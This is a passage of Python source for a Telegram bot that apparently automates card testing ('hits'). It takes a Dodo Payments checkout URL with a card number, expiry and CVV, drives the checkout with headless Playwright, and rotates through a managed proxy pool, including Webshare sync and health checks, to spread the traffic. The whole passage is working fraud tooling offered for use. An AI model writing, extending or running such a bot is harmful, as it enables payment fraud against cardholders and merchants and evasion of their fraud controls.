        last["t"] = now
        s = PROXIES.stats()
        safe_send(
            bot.edit_message_text,
            f"🔍 <b>Checking proxies</b> {done}/{total}\n"
            f"{progress_bar(done, total)}\n"
            f"🟢 alive {s['alive']}   🔴 dead {s['dead']}   ⚪ ? {s['unchecked']}",
            chat_id,
            msg_id,
        )

    result = PROXIES.check_all(progress=progress)
    elapsed = time.time() - started
    text = (
        f"✅ <b>Health check done</b> in {elapsed:.1f}s\n"
        f"🟢 alive: <b>{result['alive']}</b> / {result['total']}\n"
        f"🔴 dead: <b>{result['dead']}</b>\n\n{proxy_panel_text()}"
    )
    if msg_id:
        if not safe_send(bot.edit_message_text, text, chat_id, msg_id, reply_markup=proxy_keyboard()):
            safe_send(bot.send_message, chat_id, text, reply_markup=proxy_keyboard())
    else:
        safe_send(bot.send_message, chat_id, text, reply_markup=proxy_keyboard())


def run_webshare_sync(chat_id: int, key: str):
    try:
        urls = fetch_webshare_direct(key)
    except Exception as e:
        safe_send(bot.send_message, chat_id, f"Webshare error: {escape(str(e)[:200])}")
        return
    if not urls:
        safe_send(bot.send_message, chat_id, "Webshare returned 0 proxies.")
        return
    added, dup, bad = PROXIES.add_many(urls)
    safe_send(
        bot.send_message,
        chat_id,
        f"🔗 <b>Webshare sync</b>\nfetched={len(urls)} added={added} dup={dup} bad={bad}\n\n{proxy_panel_text()}",
        reply_markup=proxy_keyboard(),
    )


def open_proxy_panel(chat_id: int, msg_id: Optional[int], page: int = 0):
    text = proxy_panel_text(page)
    _list, pages = proxy_list_text(page)
    if msg_id:
        if safe_send(bot.edit_message_text, text, chat_id, msg_id, reply_markup=proxy_keyboard(page, pages)):
            return
    safe_send(bot.send_message, chat_id, text, reply_markup=proxy_keyboard(page, pages))


@bot.callback_query_handler(func=lambda c: True)
def on_callback(cq: CallbackQuery):
    data = cq.data or ""
    chat_id = cq.message.chat.id
    msg_id = cq.message.message_id
    try:
        bot.answer_callback_query(cq.id)
    except Exception:
        pass

    if data.startswith("mode:"):
        mode = data.split(":", 1)[1]
        if mode not in ("minimal", "two_step"):
            return
        entry = take_pending(chat_id)
        if not entry:
            safe_send(bot.edit_message_text, "⚠️ Session expired. Paste the link + card again.", chat_id, msg_id)
            return
        safe_send(bot.edit_message_text, f"🚀 Selected <b>{escape(mode_label(mode))}</b>.", chat_id, msg_id)
        run_job(chat_id, entry["data"], mode)
        return

    if data == "menu:new":
        safe_send(
            bot.edit_message_text,
            "<b>🚀 New Hit</b>\n\n"
            "Paste one line:\n"
            "<code>https://checkout.dodopayments.com/session/... | 4242424242424242 | 12/29 | 123</code>\n\n"
            "Then tap <b>Minimal</b> or <b>Two Step</b>.",
            chat_id, msg_id,
            reply_markup=main_menu_keyboard(),
        )
        return
    if data == "menu:px":
        open_proxy_panel(chat_id, msg_id)
        return
    if data == "menu:stats":
        safe_send(bot.edit_message_text, stats_text(), chat_id, msg_id, reply_markup=main_menu_keyboard())
        return
    if data == "menu:help":
        safe_send(bot.edit_message_text, HELP_TEXT, chat_id, msg_id, reply_markup=main_menu_keyboard())
        return

    if data == "px:check":
        if not PROXIES.pool:
            safe_send(bot.edit_message_text, "Pool is empty. Add proxies first.", chat_id, msg_id, reply_markup=proxy_keyboard())
            return
        safe_send(bot.edit_message_text, f"🔍 Starting health check ...\n{progress_bar(0, 1)}", chat_id, msg_id)
        threading.Thread(target=run_health_check, args=(chat_id, msg_id), daemon=True).start()
        return
    if data.startswith("px:list"):
        parts = data.split(":")
        page = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
        text, pages = proxy_list_text(page)
        safe_send(bot.edit_message_text, text, chat_id, msg_id, reply_markup=proxy_keyboard(page, pages))
        return
    if data.startswith("px:panel:"):
        page = int(data.rsplit(":", 1)[1] or 0)
        open_proxy_panel(chat_id, msg_id, page)
        return
    if data == "px:add":
        safe_send(
            bot.send_message,
            chat_id,
            "<b>➕ Add proxies</b>\n\n"
            "Send:\n<code>/proxy add http://user:pass@host:port</code>\n\n"
            "Bulk is fine, separate with spaces or commas.",
            reply_markup=proxy_keyboard(),
        )
        return
    if data == "px:rot":
        safe_send(
            bot.send_message,
            chat_id,
            "<b>🎯 Rotating endpoint</b>\n\n"
            "Set one rotating proxy URL:\n<code>/rot http://user:pass@host:port</code>\n\n"
            "Turn it off with <code>/rot off</code>.",
            reply_markup=proxy_keyboard(),
        )
        return
    if data == "px:mode":
        cur = PROXIES.settings.get("mode", "rotate")
        PROXIES.set_mode("random" if cur == "rotate" else "rotate")
        open_proxy_panel(chat_id, msg_id)
        return
    if data == "px:dead":
        n = PROXIES.clear_dead()
        open_proxy_panel(chat_id, msg_id)
        return
    if data == "px:clear":
        PROXIES.clear()
        open_proxy_panel(chat_id, msg_id)
        return
    if data == "px:ws":
        safe_send(
            bot.send_message,
            chat_id,
            "<b>🔗 Webshare sync</b>\n\n"
            "Send:\n<code>/webshare YOUR_API_KEY</code>\n\n"
            "It pulls the direct (non-rotating) proxy list.",
            reply_markup=proxy_keyboard(),
        )
        return


@bot.message_handler(content_types=["text"])
def on_text(message: Message):
    text = message.text or ""
    if text.startswith("/"):
        return
    data, err = parse_message(text)
    if not data:
        safe_send(bot.reply_to, message, f"⚠️ {escape(err)}")
        return
    if not os.path.exists(PROXY_DB) and not PROXIES.rotating_endpoint():
        safe_send(
            bot.reply_to,
            message,
            "⚠️ No proxies in pool. Add with <code>/proxy add URL</code> "
            "or set <code>/rot URL</code>, or I'll go direct.",
        )
    with PENDING_LOCK:
        PENDING[message.chat.id] = {"data": data, "ts": time.time()}
    summary = (
        f"<b>Parsed</b>\n"
        f"🔗 <code>{escape(data['url'][:80])}</code>\n"
        f"💳 <code>{escape(data['card'])}</code>\n"
        f"📅 <code>{escape(data['month'])}/{escape(data['year'])}</code>  "
        f"🔒 <code>{escape(data['cvv'])}</code>\n"
    )
    if data.get("email"):
        summary += f"✉️ <code>{escape(data['email'])}</code>\n"
    summary += "\nPick a layout:"
    safe_send(bot.reply_to, message, summary, reply_markup=mode_keyboard())


# -- entry -------------------------------------------------------
def main():
    logging.getLogger("telebot").setLevel(logging.WARNING)
    logging.getLogger("playwright").setLevel(logging.WARNING)
    if not os.path.exists(PROXY_DB) and not os.path.exists(SETTINGS_DB):
        log.info("no proxy db yet - will run direct until you add proxies")
    log.info("starting bot (workers=%s, headless=%s)", MAX_WORKERS, HEADLESS)
    while True:
        try:
            bot.infinity_polling(skip_pending=True, timeout=30, long_polling_timeout=25)
        except Exception as e:
            log.error("polling crashed: %s", e)
            time.sleep(5)


if __name__ == "__main__":
    main()